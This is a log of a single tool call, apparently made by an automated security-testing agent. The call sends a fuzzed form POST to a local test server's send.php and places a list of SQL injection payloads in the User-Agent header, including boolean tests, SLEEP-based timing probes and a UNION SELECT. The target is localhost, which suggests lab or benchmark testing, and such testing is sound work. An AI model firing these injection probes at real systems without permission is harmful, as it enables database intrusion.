# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"content-type":"application/x-www-form-urlencoded","form":{"email":"e@t.com","fullname":"a","phone":"1","subject":"s"},"fuzztag":true,"headers":{"User-Agent":"{{params(p)}}","X-Forwarded-For":"1.2.3.4"},"max-body-size":60,"max-requests":10,"method":"POST","redirect-times":0,"timeout":25,"url":"http://127.0.0.1:33084/send.php","variables":{"p":["basicUA","basicUA'","basicUA\" AND '1'='1","basicUA\" AND '1'='2","basicUA' AND SLEEP(3)-- -","basicUA'||(SELECT SLEEP(3))||'","basicUA\") AND SLEEP(3)-- -","basicUA' AND 1=1-- -","basicUA' AND 1=2-- -","basicUA' UNION SELECT 1,2,3,4-- -"]}},"identifier":"probe_ua_header"}
```

